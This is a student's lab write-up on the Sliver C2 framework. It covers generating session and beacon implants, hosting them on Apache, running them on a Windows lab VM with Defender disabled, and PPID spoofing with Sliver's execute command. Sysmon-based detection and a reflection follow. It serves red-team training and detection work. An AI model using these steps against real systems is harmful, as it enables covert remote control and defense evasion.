## Framework. 

The lab contains several tasks that will help you to understand C2 frameworks and how we can take advantage of their capabilities when conducting a red team or breach and attack simulation. The goal is to understand the different Tactics, Techniques, and Procedures (TTPs) used by threat actors so we can build better detection capabilities.


## Objectives

**In today’s hands-on labs, you will perform the following:**

* Task #1 — Working with Sliver
* Task #2 — Creating and Using Implants
* Task #3 — Interacting with Our Sessions
* Task #4 — PPID Spoofing
* Task #6 — Process Injection
* Task #7 — Reflection


## Outcomes

**At the end of these tasks, you should be able to:**

* Deploy a Sliver C2 framework
* Perform different Process Injection, PPID Spoofing, Migration, etc
* Understand and update the Sysmon configuration to whitelist and monitor events
* Perform network investigations using Zeek logs


## Requirements

For this lab, I assume you have an up-and-running Ubuntu Linux and a Kali Linux system.

### Virtual Machines:
 
* GOAD Windows VMs
* Kali Linux = 10.2.10.181 (Double check, your machines may have different IPs)
* Ubuntu Server = 10.2.10.207

## Task #1  — Working with Sliver

Let’s first start by installing Sliver C2 on our Kali Linux system. This can be done using the apt package manager to install Sliver.

`sudo apt install sliver`

Note: May need to run sudo apt update --fix-missing first if the install fails.

On your Kali system, open a terminal and prepare at least two tabs. We will be using one tab to access the Sliver server and another for the Sliver client.

**1.1. Starting Sliver**

One of your open tabs, run the command below.

`sliver-server`

This should run the Sliver C2 server and welcome you with a message similar to the message seen in figure 1.1 below.

<img width="484" height="271" alt="image" src="https://github.com/user-attachments/assets/0b9d82ba-b0b6-46a2-a0ca-26015562c305" />

Now before we have our first operator connect to the server, we need to enable the multi-player mode on the Sliver server. This can be done using the “multiplayer” command as seen below.

`[server] multiplayer`

Now if we run the jobs command we should be able to see that our server is ready and operators can start connecting to the server. Similar to your results could be seen in figure 1.2 below.


# Deliverable #1.1 - What is the protocol and port number that the server is running on?

<img width="312" height="136" alt="image" src="https://github.com/user-attachments/assets/a7474ce5-e67d-4601-8a86-35511d7a353c" />

**1.2. New Client**

Now if you go to another tab and run the Sliver client, it should not be able to connect to the server yet. We need to define a new operator as seen below and figure 1.3.

`[server] sliver > new-operator -n forsec --permissions all -l 10.2.10.XXX`

Note: Make sure to change the IP address to your kali machine IP address. 

<img width="495" height="86" alt="image" src="https://github.com/user-attachments/assets/e9e394e3-bc76-4529-ab4b-e4ba19be443d" />

Now if you go to another tab and import the Sliver client configuration as seen in figure 1.4.

<img width="419" height="39" alt="image" src="https://github.com/user-attachments/assets/b488569c-0b9c-4958-9383-fccb9688950f" />

Now if you run the Sliver client, it should be able to connect to the team server and we should be able to receive a welcome message too, similar to the one in figure 1.5.

<img width="650" height="289" alt="image" src="https://github.com/user-attachments/assets/cfa01e1a-6477-46f9-9fee-d58d008fb0a3" />

## Task #2 — Creating and Using Implants

In this task we will start by creating our profiles and two different types of implants: sessions and beacons.

Since we will be generating different types of implants, it is easier to create profiles and then use those profiles as a base to build implants.

**2.1. Creating Session Implant**

Let us first create the profile that we need, which can be seen in the command below.

<img width="691" height="42" alt="image" src="https://github.com/user-attachments/assets/65ede893-8bde-4728-9fa5-8616f9a6568c" />

Note: Make sure to change the IP address to your Kali machine IP address
	Also note the number of dashes used. It is possible to make incomplete profiles that won’t be recognized in 2.2. If so restart 2.1 with different names such as windows-session2.

**Breakdown of the options:**

* new: to tell Sliver we want to create a new profile
* mtls: the type of communication channel to be used
* format: the type of implant
* os: the targeted operating system
* arch: the architecture used by our targeted system
* windows-session: the name of our new profile (it could be anything of your choice)

<img width="676" height="54" alt="image" src="https://github.com/user-attachments/assets/077a6e99-bdab-4e45-9876-7ff83d211d5d" />

**Let’s create our beacon profile using the following:**

<img width="862" height="44" alt="image" src="https://github.com/user-attachments/assets/ccfd5bf2-6b12-4067-b5da-866d0e9092e5" />

**Breakdown of the new options:**

* seconds: duration to connect back to the C2
* jitter: randomize the call back to home
* windows-beacon: the name used for this profile (it could be anything of your choice)

# Deliverable 2.1# - Submit a screenshot showing the successful creation of the two profiles mentioned above. Your screenshot should show something similar to what is seen in figure 2.1 below.

<img width="854" height="84" alt="image" src="https://github.com/user-attachments/assets/e21d5e15-d8ee-4182-a9e8-cc0534bdb87a" />

**2.2. Generating Implants & Starting a Web Server**

We can use the two commands below to generate a session and beacon implant:
	Compiling will take a few minutes and is normal.

`sliver > profiles generate --save /home/kali/Public/implant.exe windows-session`

<img width="602" height="108" alt="image" src="https://github.com/user-attachments/assets/ab7556bf-ec5e-419d-9968-c38af7bb0794" />

`sliver > profiles generate --save /home/kali/Public/beacon.exe windows-beacon`

<img width="626" height="85" alt="image" src="https://github.com/user-attachments/assets/95b962fe-cf58-4aec-b117-05744a3a9e91" />

Before we host them to be used, let us navigate to the ~/Public directory and check the type of implants we just created using the Linux “file” command:

`file implant.exe beacon.exe`

# Deliverable 2.2# - Submit a screenshot similar to what is seen in figure 2.5 that shows the type of implants you just created.

<img width="518" height="56" alt="image" src="https://github.com/user-attachments/assets/1796cf0a-2083-4891-aa93-6846e70234cb" />

**Starting a Web Server using apache**

To install use the following command:

`sudo apt install apache2`

`To start the server:`

`sudo systemctl start apache2`

`You can also check the status of the web server with:`

`sudo systemctl status apache2`

You should now see something similar to the following.

<img width="956" height="274" alt="image" src="https://github.com/user-attachments/assets/f39deaf3-1a61-4762-b543-dd0073ffd65f" />

**2.3. Preparing a Directory for Our Files**

Copying the Files to the Web Server Webroot
Now that we have all the files we need, let's go ahead and copy the files to the Apache Web Server root directory. Before you copy any file and for organizational purposes only, create a directory named files and then copy the files into it. This can be done using the commands below:

`sudo mkdir /var/www/html/files`

Now copy the files:

`sudo cp /home/kali/Public/*.exe /var/www/html/files`

Let's make sure we have the proper permissions on the directory and the files:

`sudo chmod -R 755 /var/www/html/files/`

if you want to verify, use the command below:

ls -lha /var/www/html/files/

<img width="395" height="135" alt="image" src="https://github.com/user-attachments/assets/4a5c7426-5f0c-49cb-8321-ee9c866021f2" />

## Task #3 — Interacting with Our Sessions

In this task we will be interacting with our Sliver sessions. On the sliver client, run the sessions command to see what sessions are available.

`sessions`


**3.1. Activating mtls Listener**

Before we download and run our implants, let's first activate the MTLS listener. This can be done using the mtls command. If everything is going as expected, then you should be able to see something similar to what is in figure 3.1.

`mtls`

<img width="374" height="162" alt="image" src="https://github.com/user-attachments/assets/20abf876-5907-40af-9961-b0843c1386a4" />

**3.2. Downloading and Deploying Our Implants**

Now that we have our listener and all the files we need go to the victim system we want to test, use your browser to navigate to the IP address of our Kali Linux system (e.g. http://10.2.10.181/files/) and then download the implants we created.

Now on the Victim, right click on the implant.exe and make sure to run the executable as administrator. If you get the Windows protected your PC message as seen below, then click on More Info and then click the Run anyway button.

**Note: make sure to disable Windows Defender.**

At this point the implant should start its execution and should connect back to our C2. Go back to your Kali system and check your sessions.

<img width="956" height="536" alt="image" src="https://github.com/user-attachments/assets/14615b4e-add1-411f-9018-d446ab364a2b" />

Now use the “use” command to interact with a session of your choice.

sliver > use <session-id>

sliver > use sessions

Note: this command should be used on the sliver client tab

# Deliverable 3.1# - Submit proof that you have connected to the victim system, this could be by running the “ifconfig” command or anything or your choice (e.g. whoami, ls, etc).

<img width="1736" height="598" alt="image" src="https://github.com/user-attachments/assets/e545b4a2-d5b6-4d7a-b6e5-637b1b12fe07" />

**Day later i went back to working on this assignment had to redo the injection **

<img width="709" height="452" alt="image" src="https://github.com/user-attachments/assets/5a0b7b63-94ca-4acc-b20b-2f0590b73907" />

## Task #4 — PPID Spoofing.

**4.1. Find the PID of explorer.exe:**

Use the ps command in Sliver to list processes:

`ps`

Look for explorer.exe and note its PID (e.g., 3832).

<img width="262" height="25" alt="image" src="https://github.com/user-attachments/assets/e0f9ebd9-9d3e-4a5e-809d-72b20628db4a" />

The proper syntax for the execute command in Sliver C2 to perform PPID spoofing is:

`execute -p 3496 "C:\Windows\System32\calc.exe"`

# Deliverable 4.1# - Submit proof showing that  calc.exe has started.

<img width="1906" height="726" alt="image" src="https://github.com/user-attachments/assets/4a2e8469-10a3-4e72-aed3-5c9d4e54a99d" />

**4.2. Verifying PPID Spoofing**

To confirm that PPID spoofing worked, you can use tools like Process Explorer or Sysinternals on the victim machine:

Open Process Explorer: Launch Process Explorer on the victim machine.

Locate the New Process: Find mspaint.exe in the process list as seen in figure 4.1.

<img width="682" height="131" alt="image" src="https://github.com/user-attachments/assets/74a240fe-f01f-40fe-80cb-7495f68a4340" />

**4.3. Detection with Sysmon**

To detect PPID spoofing, you can configure Sysmon to log ProcessCreate events and monitor for anomalies in the ParentProcessId field.

Detecting PPID spoofing using Sysmon can be tricky because Sysmon does not directly log the PPID (Parent Process ID) in a straightforward way. However, you can configure Sysmon to log ProcessCreate events and analyze the ParentProcessId field to detect anomalies.


Deliverable 4.2# - You are required to repeat the process and spoof notepad.exe to run out of svchost.exe. You will need to make sure that your Sysmon configuration file is logging this and then provide proof that shows notepad.exe has svchost.exe as a parent.

4.4. Analyze Sysmon Logs for PPID Spoofing
Once Sysmon is configured, you can analyze the logs to detect PPID spoofing.

What to Look For
Unexpected Parent Processes: Look for processes with unusual parent processes. For example, if mspaint.exe is spawned by a non-standard parent (e.g., cmd.exe instead of explorer.exe), it could indicate PPID spoofing.
Anomalies in Parent-Child Relationships: Investigate processes where the parent process does not typically spawn the child process. For example, explorer.exe is a common parent for user-initiated applications like mspaint.exe. If mspaint.exe is spawned by svchost.exe, it could be suspicious.

Detecting PPID Spoofing: To detect PPID spoofing, you need to have a good Baseline of Normal Behavior:
Understand the typical parent-child relationships on your system. For example:
explorer.exe often spawns user-initiated applications like mspaint.exe, notepad.exe, etc.
svchost.exe or services.exe typically spawns system services.

Identify Anomalies: Look for processes where the parent process does not match the expected behavior. For example:
If mspaint.exe is spawned by cmd.exe or powershell.exe, it could indicate PPID spoofing.
If a system service is spawned by explorer.exe, it could be suspicious.

# Deliverable #7.1 – Reflection

This lab was a solid introduction to adversary simulation using the Sliver C2 framework. Setting up the server in multiplayer mode, creating a new operator, and generating session and beacon implants from profiles went smoothly once I had the correct command syntax. Hosting the implants on a simple Apache web server also showed how little infrastructure an attacker actually needs to deliver a payload.

The PPID spoofing task was more challenging. A few of my attempts failed or fell back to the implant’s own PID, which turned out to be related to integrity-level mismatches between the implant and the target parent process. Testing a few different target processes helped clarify that this was a known limitation rather than a mistake on my part. On the detection side, configuring Sysmon to log ProcessCreate events and checking the ParentProcessId field showed how important a solid baseline of normal parent-child process behavior is for spotting anomalies.

For improvement, I’d build a clearer before/after comparison of Sysmon logs to make spoofed activity easier to spot, and I’d double-check listener and network connectivity earlier, since that’s where most of my troubleshooting time went. Overall, the lab connected the attacker and defender perspectives well: understanding how PPID spoofing works made the detection logic in Sysmon much clearer.









































